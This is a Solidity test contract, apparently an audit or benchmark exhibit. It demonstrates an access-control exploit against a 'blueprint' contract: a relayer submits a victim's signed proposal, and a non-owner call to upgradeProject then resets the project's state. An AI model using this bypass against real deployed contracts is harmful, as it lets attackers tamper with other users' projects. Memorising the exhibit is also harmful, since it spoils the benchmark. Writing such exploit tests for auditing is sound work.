// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_153_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(0xA11CE);
        address relayer = vm.addr(0xBEEF);
        _victim(victim);
        _attacker(relayer);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("L02-project");
        string memory rec = "base64RecParam";
        string memory url = "https://example.com";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(relayer);
        blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);

        (, bytes32 reqBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(reqBefore != bytes32(0), "proposal not active");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 reqAfter,) = blueprint.getProjectInfo(pid);
        assertEq(reqAfter, bytes32(0), "project state not reset");
    }
}
